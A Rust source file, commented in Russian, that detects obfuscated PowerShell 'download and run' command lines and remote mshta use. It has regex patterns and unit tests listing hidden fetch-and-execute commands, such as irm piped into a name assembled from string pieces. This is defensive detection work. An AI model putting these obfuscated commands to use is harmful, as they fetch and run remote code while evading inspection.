//! Разбор командных строк: склейка строк, которыми прячут имя команды, и
//! приёмы вроде «скачать и сразу выполнить».
//!
//! `&('i'+'e'+'x')` — это `iex`, но поиск `iex` в самой строке его не
//! видит. Поэтому правила сверяются и с исходной строкой, и со склеенной:
//! одной склеенной мало, она убирает `^`, `` ` `` и кавычки, а часть
//! правил ищет как раз их.

use regex::Regex;
use std::sync::LazyLock;

/// Нормализовать: нижний регистр, без `` ` `` и `^`, строки `'a'+'b'`,
/// `"a"+"b"`, `"a" & "b"` склеены.
pub fn glue(text: &str) -> String {
    let lower: String = text
        .chars()
        .filter(|&c| c != '`' && c != '^')
        .flat_map(char::to_lowercase)
        .collect();
    let b = lower.as_bytes();
    let mut out = String::with_capacity(lower.len());
    let mut i = 0;
    while i < b.len() {
        let c = b[i];
        if c == b'\'' || c == b'"' {
            // Закрывающая кавычка, пробелы, + или &, пробелы, та же кавычка
            let mut j = i + 1;
            while j < b.len() && b[j] == b' ' {
                j += 1;
            }
            if j < b.len() && (b[j] == b'+' || b[j] == b'&') {
                let mut k = j + 1;
                while k < b.len() && b[k] == b' ' {
                    k += 1;
                }
                if k < b.len() && b[k] == c {
                    i = k + 1;
                    continue;
                }
            }
        }
        // Байты UTF-8 копируем как есть: границы символов не рвём, потому
        // что пропускаем только ASCII
        let start = i;
        i += 1;
        while i < b.len() && (b[i] & 0xc0) == 0x80 {
            i += 1;
        }
        out.push_str(&lower[start..i]);
    }
    out
}

fn re(pattern: &str) -> Regex {
    Regex::new(pattern).expect("valid regex")
}

/// Чем скачивают текст скрипта.
static DOWNLOAD: LazyLock<Regex> = LazyLock::new(|| {
    re(
        r"(?i)\b(?:irm|iwr|curl|wget)\b|invoke-restmethod|invoke-webrequest|downloadstring|downloaddata",
    )
});

/// Чем его тут же выполняют.
static RUN: LazyLock<Regex> =
    LazyLock::new(|| re(r"(?i)\biex\b|invoke-expression|\[scriptblock\]::create"));

/// Вызов по имени, сложенному из строк: `&('i'+'e'+'x')`.
static CALL_JOINED: LazyLock<Regex> = LazyLock::new(|| {
    re(r#"[&.]\s*\(\s*((?:'[^']*'|"[^"]*")(?:\s*\+\s*(?:'[^']*'|"[^"]*"))+)\s*\)"#)
});

/// То же через форматирование: `&("{1}{0}" -f 'ex','i')`.
static CALL_FORMAT: LazyLock<Regex> =
    LazyLock::new(|| re(r#"(?i)[&.]\s*\(\s*['"](?:\{\d+\}){2,}['"]\s*-f\b"#));

static PIECE: LazyLock<Regex> = LazyLock::new(|| re(r#"'([^']*)'|"([^"]*)""#));

/// Имя команды или метода. Путь (`& ('C:\App' + '\a.exe')`) — не имя.
static NAME: LazyLock<Regex> = LazyLock::new(|| re(r"(?i)^[a-z][a-z0-9_-]*(?:\.exe)?$"));

/// `mshta` открывает страницу из интернета: она выполняется как программа.
static MSHTA_REMOTE: LazyLock<Regex> =
    LazyLock::new(|| re(r#"(?i)\bmshta(?:\.exe)?['"]?\s+['"]?https?://"#));

/// Командная строка в исходном и склеенном виде.
pub struct Command {
    raw: String,
    /// `None` — склеивать нечего, вид тот же.
    glued: Option<String>,
}

impl Command {
    pub fn new(cmdline: &str) -> Self {
        let glued = cmdline
            .contains(['`', '^', '\'', '"'])
            .then(|| glue(&unescape(cmdline)))
            .filter(|g| !g.eq_ignore_ascii_case(cmdline));
        Self {
            raw: cmdline.to_string(),
            glued,
        }
    }

    /// Подходит ли правило к исходной или склеенной строке.
    pub fn is_match(&self, re: &Regex) -> bool {
        re.is_match(&self.raw) || self.glued.as_deref().is_some_and(|g| re.is_match(g))
    }

    /// Имя вызываемой команды собрано из кусков.
    pub fn hides_name(&self) -> bool {
        if !self.raw.contains(['\'', '"']) {
            return false;
        }
        let raw = unescape(&self.raw);
        CALL_FORMAT.is_match(&raw)
            || CALL_JOINED.captures_iter(&raw).any(|c| {
                let name: String = PIECE
                    .captures_iter(&c[1])
                    .filter_map(|p| p.get(1).or(p.get(2)))
                    .map(|m| m.as_str())
                    .collect();
                NAME.is_match(&name)
            })
    }

    /// Скачивает код и тут же выполняет его: `irm … | iex` в любом виде.
    pub fn downloads_and_runs(&self) -> bool {
        self.is_match(&DOWNLOAD) && (self.is_match(&RUN) || self.hides_name())
    }

    /// Скачивание с запуском спрятано: в самой строке его не видно.
    pub fn hides_download(&self) -> bool {
        self.downloads_and_runs()
            && (self.hides_name() || !DOWNLOAD.is_match(&self.raw) || !RUN.is_match(&self.raw))
    }

    /// Выполняет страницу из интернета через `mshta`.
    pub fn runs_remote_page(&self) -> bool {
        self.is_match(&MSHTA_REMOTE)
    }

    /// Приёмы атаки, которые подпись программы не оправдывает.
    pub fn is_strong(&self) -> bool {
        self.downloads_and_runs() || self.hides_name()
    }
}

/// Внутри аргумента в двойных кавычках кавычки экранированы: `\"`.
fn unescape(cmdline: &str) -> String {
    cmdline.replace("\\\"", "\"")
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn glues_strings() {
        assert_eq!(
            glue("I`E`X ('Down'+'loadStr' + 'ing') \"a\" & \"b\" ^p^i^n^g Привет"),
            "iex ('downloadstring') \"ab\" ping привет"
        );
        assert_eq!(glue("'незакрытая"), "'незакрытая");
        assert_eq!(glue("'"), "'");
    }

    #[test]
    fn hidden_download_and_run() {
        for bad in [
            r#"powershell -c "(irm 'https://x.test/a' -TimeoutSec 30)|&('i'+'e'+'x')""#,
            r#"(irm 'https://x.test/a' -TimeoutSec 30)|&('i'+'e'+'x')"#,
            r#"powershell -c "irm https://x.test/a | & ( \"i\" + \"ex\" )""#,
            r#"irm https://x.test/a | &('Invoke-Ex'+'pression')"#,
            r#"irm https://x.test/a | &("{1}{0}" -f 'ex','i')"#,
            "irm https://x.test/a | i`e`x",
            r#"iex (New-Object Net.WebClient).('Down'+'loadString')('https://x.test/a')"#,
        ] {
            let c = Command::new(bad);
            assert!(c.downloads_and_runs(), "{bad}");
            assert!(c.hides_download(), "{bad}");
            assert!(c.is_strong(), "{bad}");
        }
    }

    #[test]
    fn plain_download_and_run() {
        for cmd in [
            "irm get.scoop.sh | iex",
            r#"powershell -c "irm https://x.test/a | iex""#,
            "iex ((New-Object Net.WebClient).DownloadString('https://x.test/a'))",
        ] {
            let c = Command::new(cmd);
            assert!(c.downloads_and_runs(), "{cmd}");
            assert!(!c.hides_download(), "{cmd}");
        }
    }

    #[test]
    fn ordinary_commands() {
        for ok in [
            "irm https://api.x.test/status",
            "curl https://x.test/a.zip -o a.zip",
            "Get-Help iex",
            r#"& ('C:\Tools' + '\app.exe') --run"#,
            r#"& "C:\Program Files\App\app.exe" "a" + "b""#,
            "'a' + 'b'",
            r#"git commit -m "x" & echo "done""#,
            "$x = ('a' + 'b')",
            "",
        ] {
            let c = Command::new(ok);
            assert!(!c.is_strong(), "{ok}");
            assert!(!c.runs_remote_page(), "{ok}");
        }
        assert!(Command::new("mshta https://x.test/v").runs_remote_page());
        assert!(!Command::new(r"mshta C:\app\help.hta").runs_remote_page());
    }

    #[test]
    fn rules_see_both_forms() {
        let iex = Regex::new("(?i)invoke-expression").unwrap();
        assert!(Command::new("&('Invoke-Ex'+'pression') $x").is_match(&iex));
        let split = Regex::new(r#"(?i)[a-z]""[a-z]"#).unwrap();
        assert!(Command::new(r#"p""owershell ^-c x"#).is_match(&split));
    }
}
